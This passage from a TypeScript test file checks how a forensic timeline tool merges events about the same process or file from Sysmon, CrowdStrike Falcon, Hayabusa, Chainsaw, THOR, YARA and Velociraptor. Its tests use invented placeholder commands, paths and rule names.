    start("f1", "CrowdStrike Falcon", `CrowdStrike Falcon: Process started - ${COMMAND} @ WS01`, {
      severity,
    });
  const count = (text: string, part: string) => text.split(part).length - 1;

  it("two rules and another tool's row: one row, both names", () => {
    const out = correlateEvents([rule("c1", "Invented Rule One"), sysmon, rule("c2", "Invented Rule Two")]);
    expect(out).toHaveLength(1);
    expect(count(out[0].description, "Invented Rule One")).toBe(1);
    expect(count(out[0].description, "Invented Rule Two")).toBe(1);
    expect(out[0].description).toMatch(/ \[also matched rule: Invented Rule (?:One|Two)\]$/);
  });

  it("one rule and a CrowdStrike row of the same grade: the Falcon text names the rule", () => {
    const out = correlateEvents([rule("c1", "HackTool - Invented Dumper"), falcon("High")]);
    expect(out).toHaveLength(1);
    expect(out[0].description).toBe(
      `CrowdStrike Falcon: Process started - ${COMMAND} @ WS01 [also matched rule: HackTool — Invented Dumper]`,
    );
  });

  it("a second pass, a re-import and another pass's note change nothing", () => {
    const rules = [rule("c1", "Invented Rule One"), falcon("High"), rule("c2", "Invented Rule Two")];
    const [first, ...rest] = correlateEvents(rules);
    expect(rest).toEqual([]);
    expect(correlateEvents([first])).toEqual([first]);
    const noted = {
      ...first,
      description: `${first.description} [unexpected parent: started by winword.exe]`,
    };
    const again = correlateEvents([noted, ...rules.map((e) => ({ ...e, id: `again-${e.id}` }))]);
    expect(again).toHaveLength(1);
    expect(again[0].description).toBe(noted.description);
  });

  it("the same rule from two tools gives no note", () => {
    const hayabusa = start(
      "h1",
      "Hayabusa",
      `Hayabusa: HackTool — Invented Dumper (EID 1 Sysmon) — Cmdline=${COMMAND} @ WS01`,
    );
    const out = correlateEvents([rule("c1", "HackTool - Invented Dumper"), hayabusa]);
    expect(out).toHaveLength(1);
    expect(out[0].description).not.toContain("also matched rule");
  });

  it("a path or a hash inside a rule name is not read as the row's own", () => {
    const names = `Run of C:\\Tools\\other.exe ${"ab".repeat(32)}`;
    const named = ev({ id: "f1", description: `CrowdStrike Falcon: started [also matched rule: ${names}]` });
    expect(eventPath(named)).toBeUndefined();
    expect(eventHashes(named)).toEqual([]);
  });
});

// #4248: Falcon writes the program path on its disk volume, the other tools with a drive letter.
describe("correlateEvents reads a device path and a drive path as one file (#4248)", () => {
  const COMMAND = "invented.exe -run one";
  const REST = "Tools\\invented.exe";
  const DRIVE = `C:\\${REST}`;
  const DEVICE = `\\Device\\HarddiskVolume3\\${REST}`;
  const start = (id: string, source: string, path: string, over: Partial<ForensicEvent> = {}) =>
    ev({
      id,
      description: `${source}: process started - ${COMMAND} @ WS01`,
      sources: [source],
      asset: "WS01",
      pid: 4321,
      processName: "invented.exe",
      commandLine: COMMAND,
      path,
      ...over,
    });
  const at = (second: number) => `2026-05-26T12:00:0${second}Z`;
  const sysmon = start("s1", "Sysmon", DRIVE);
  const falcon = start("f1", "CrowdStrike Falcon", DEVICE);

  it.each([
    ["Sysmon first", [sysmon, falcon]],
    ["Falcon first", [falcon, sysmon]],
  ])("one process ID: one row with both tools and the drive letter (%s)", (_name, rows) => {
    const out = correlateEvents(rows);
    expect(out).toHaveLength(1);
    expect(out[0].sources).toEqual(expect.arrayContaining(["Sysmon", "CrowdStrike Falcon"]));
    expect(out[0].path).toBe(DRIVE);
    expect(correlateEvents(out)).toEqual(out);
  });

  it("one command line under two process IDs: two rows (#4269)", () => {
    const out = correlateEvents([typedStart(sysmon), typedStart({ ...falcon, pid: 8765 })]);
    expect(out.map((e) => e.pid)).toEqual([4321, 8765]);
  });

  it("the joined row still joins a later row about the same drive-letter file", () => {
    // The Falcon row is shown (longer text), so only the kept drive letter can match the later row.
    const shown = { ...falcon, description: `${falcon.description} (parent explorer.exe)` };
    const [joined] = correlateEvents([sysmon, shown]);
    expect(joined.description).toContain("CrowdStrike Falcon");
    const amcache = ev({ id: "a1", description: "Amcache entry", sources: ["Amcache"], asset: "WS01" });
    const out = correlateEvents([joined, { ...amcache, path: DRIVE }]);
    expect(out).toHaveLength(1);
    expect(out[0].sources).toContain("Amcache");
  });

  it.each([
    ["two drive letters", DRIVE, `D:\\${REST}`],
    ["two disk volumes", DEVICE, `\\Device\\HarddiskVolume5\\${REST}`],
    ["two folders", DRIVE, "\\Device\\HarddiskVolume3\\Other\\invented.exe"],
    ["a path with no volume", DRIVE, `\\${REST}`],
    ["a shadow copy", DRIVE, `\\Device\\HarddiskVolumeShadowCopy3\\${REST}`],
  ])("keeps %s as two rows", (_name, a, b) => {
    expect(correlateEvents([start("a", "Sysmon", a), start("b", "CrowdStrike Falcon", b)])).toHaveLength(2);
  });

  it("a device-form row does not bridge two drives", () => {
    const out = correlateEvents([
      start("s1", "Sysmon", DRIVE, { timestamp: at(0) }),
      start("f1", "CrowdStrike Falcon", DEVICE, { timestamp: at(1) }),
      start("c1", "Chainsaw", `D:\\${REST}`, { timestamp: at(2) }),
    ]);
    expect(out.map((e) => e.path)).toEqual([DRIVE, `D:\\${REST}`]);
    expect(correlateEvents(out)).toEqual(out);
  });

  // The joined row shows the drive letter, so it must remember the volume number for a later import.
  describe("a joined row remembers its disk volume for the next merge", () => {
    const FIVE = `\\Device\\HarddiskVolume5\\${REST}`;
    const other = start("f2", "CrowdStrike Falcon", FIVE, { timestamp: at(2) });
    const membersOf = (rows: ForensicEvent[]) =>
      rows.map((e) => ({ path: e.path, sources: [...(e.sources ?? [])].sort() }));

    it.each([
      ["Sysmon first", [sysmon, falcon]],
      ["Falcon first", [falcon, sysmon]],
    ])("another volume imported later stays its own row, as in one import (%s)", (_name, rows) => {
      const staged = correlateEvents([...correlateEvents(rows), other]);
      expect(staged).toHaveLength(2);
      expect(staged[1].path).toBe(FIVE);
      expect(membersOf(staged)).toEqual(membersOf(correlateEvents([...rows, other])));
      expect(correlateEvents(staged)).toEqual(staged);
    });

    it("the volume survives a second join and the stored form", () => {
      const chainsaw = start("c1", "Chainsaw", DRIVE);
      const twice = correlateEvents([...correlateEvents([sysmon, falcon]), chainsaw]);
      expect(twice).toHaveLength(1);
      const stored = JSON.parse(JSON.stringify(twice)) as ForensicEvent[];
      expect(correlateEvents([...stored, other])).toHaveLength(2);
    });

    it("the same volume, and a re-import of either tool's row, still join", () => {
      const [joined] = correlateEvents([sysmon, falcon]);
      for (const again of [sysmon, falcon])
        expect(correlateEvents([joined, { ...again, id: `again-${again.id}` }])).toHaveLength(1);
    });

    it("the drive letter is kept too when a re-read row shows the device form again", () => {
      const [joined] = correlateEvents([sysmon, falcon]);
      const reread = { ...joined, path: DEVICE };
      expect(correlateEvents([reread, start("c1", "Chainsaw", `D:\\${REST}`)])).toHaveLength(2);
      expect(correlateEvents([reread, start("c1", "Chainsaw", DRIVE)])).toHaveLength(1);
    });

    it("rows that know one volume spelling gain no field", () => {
      const out = correlateEvents([sysmon, start("c1", "Chainsaw", DRIVE)]);
      expect(out).toHaveLength(1);
      expect(out[0]).not.toHaveProperty("pathVolumes");
    });
  });
});

// #4249: the hash step joins the rows of one scanner too, and two rules on one file are normal output.
describe("correlateEvents keeps the name of every scanner rule that matched one file (#4249)", () => {
  const sha256 = "ab".repeat(32);
  const file = "C:\\Tools\\invented.exe";
  const yara = (id: string, rule: string) =>
    ev({ id, description: `YARA: ${rule} on invented.exe`, sources: ["SO-CRATES", "YARA"], sha256 });
  const thor = (id: string, rule: string) =>
    ev({
      id,
      description: `THOR Warning [Filescan]: Possibly Dangerous file found — ${file} | YARA rule ${rule} / Finds it`,
      sources: ["THOR"],
      path: file,
      sha256,
    });
  const collected = (id: string, rule: string) =>
    ev({
      id,
      description: "THOR Warning [Filescan]: Possibly Dangerous file found — invented.exe",
      message: `file: ${file}\nreason 1: YARA rule ${rule} / Finds it (${rule}) [score 75]`,
      sources: ["Velociraptor"],
      path: file,
      sha256,
    });
  const count = (text: string, part: string) => text.split(part).length - 1;

  it.each([
    ["two SO-CRATES YARA rules", [yara("a", "Invented_One"), yara("b", "Invented_Two")]],
    ["two THOR rules", [thor("a", "Invented_One"), thor("b", "Invented_Two")]],
    ["two THOR rules from Velociraptor", [collected("a", "Invented_One"), collected("b", "Invented_Two")]],
    ["a YARA rule and a THOR rule", [yara("a", "Invented_One"), thor("b", "Invented_Two")]],
    ["THOR from Velociraptor and YARA", [collected("a", "Invented_One"), yara("b", "Invented_Two")]],
  ])("%s: one row, both names, and a second import adds none", (_what, rows) => {
    const out = correlateEvents(rows);
    expect(out).toHaveLength(1);
    const text = `${out[0].description}\n${out[0].message ?? ""}`;
    expect(text).toContain("Invented_One");
    expect(text).toContain("Invented_Two");
    expect(count(out[0].description, "[also matched rule: ")).toBe(1);
    const again = correlateEvents([out[0], ...rows.map((e) => ({ ...e, id: `again-${e.id}` }))]);
    expect(again).toHaveLength(1);
    expect(again[0].description).toBe(out[0].description);
  });

  it("the same rule from two scanners gives no note", () => {
    const out = correlateEvents([yara("a", "Invented_One"), thor("b", "invented_one")]);
    expect(out).toHaveLength(1);
    expect(out[0].description).not.toContain("also matched rule");
  });

  it("keeps the note when the details of a hidden THOR row move to another tool's row", () => {
    const falcon = ev({
      id: "f1",
      description: `CrowdStrike Falcon: File written - ${file}`,
      sources: ["CrowdStrike Falcon"],
      path: file,
      sha256,
    });
    const rows = [falcon, collected("a", "Invented_One")];
    const [first, ...rest] = correlateEvents(rows);
    expect(rest).toEqual([]);
    expect(first.description).toContain("[also matched rule: Invented_One]");
    const [again] = correlateEvents([first, ...rows.map((e) => ({ ...e, id: `again-${e.id}` }))]);
    expect(again.description).toBe(first.description);
  });
});

describe("correlateEvents never joins two typed process starts with different IDs (#4269)", () => {
  const start = (id: string, source: string, pid: number, over: Partial<ForensicEvent> = {}) =>
    typedStart(
      ev({
        id,
        description: `${source}: process started`,
        sources: [source],
        asset: "WS01",
        pid,
        processName: "invented.exe",
        commandLine: "invented.exe -run one",
        path: "C:\\Tools\\invented.exe",
        ...over,
      }),
    );
  const other = start("f2", "CrowdStrike Falcon", 5432);

  it("a joined row keeps its ID, so a later import cannot add a second one", () => {
    const [joined, ...rest] = correlateEvents([
      start("s1", "Sysmon", 4321),
      start("f1", "CrowdStrike Falcon", 4321),
    ]);
    expect(rest).toHaveLength(0);
    const out = correlateEvents([joined, other]);
    expect(out.map((e) => e.pid)).toEqual([4321, 5432]);
    expect(correlateEvents(out)).toEqual(out);
  });

  it("a shown row with no ID does not bridge a second one on the next pass", () => {
    const shown = typedStart(
      ev({
        id: "h1",
        description: "Hayabusa: process started, the longer text of the record",
        severity: "Critical",
        sources: ["Hayabusa"],
        asset: "WS01",
        sourceRecordId: "evtx:security:1",
      }),
    );
    const [joined] = correlateEvents([
      shown,
      start("c1", "Chainsaw", 4321, { sourceRecordId: "evtx:security:1" }),
    ]);
    expect(joined.pid).toBe(4321);
    expect(correlateEvents([joined, other])).toHaveLength(2);
  });
});
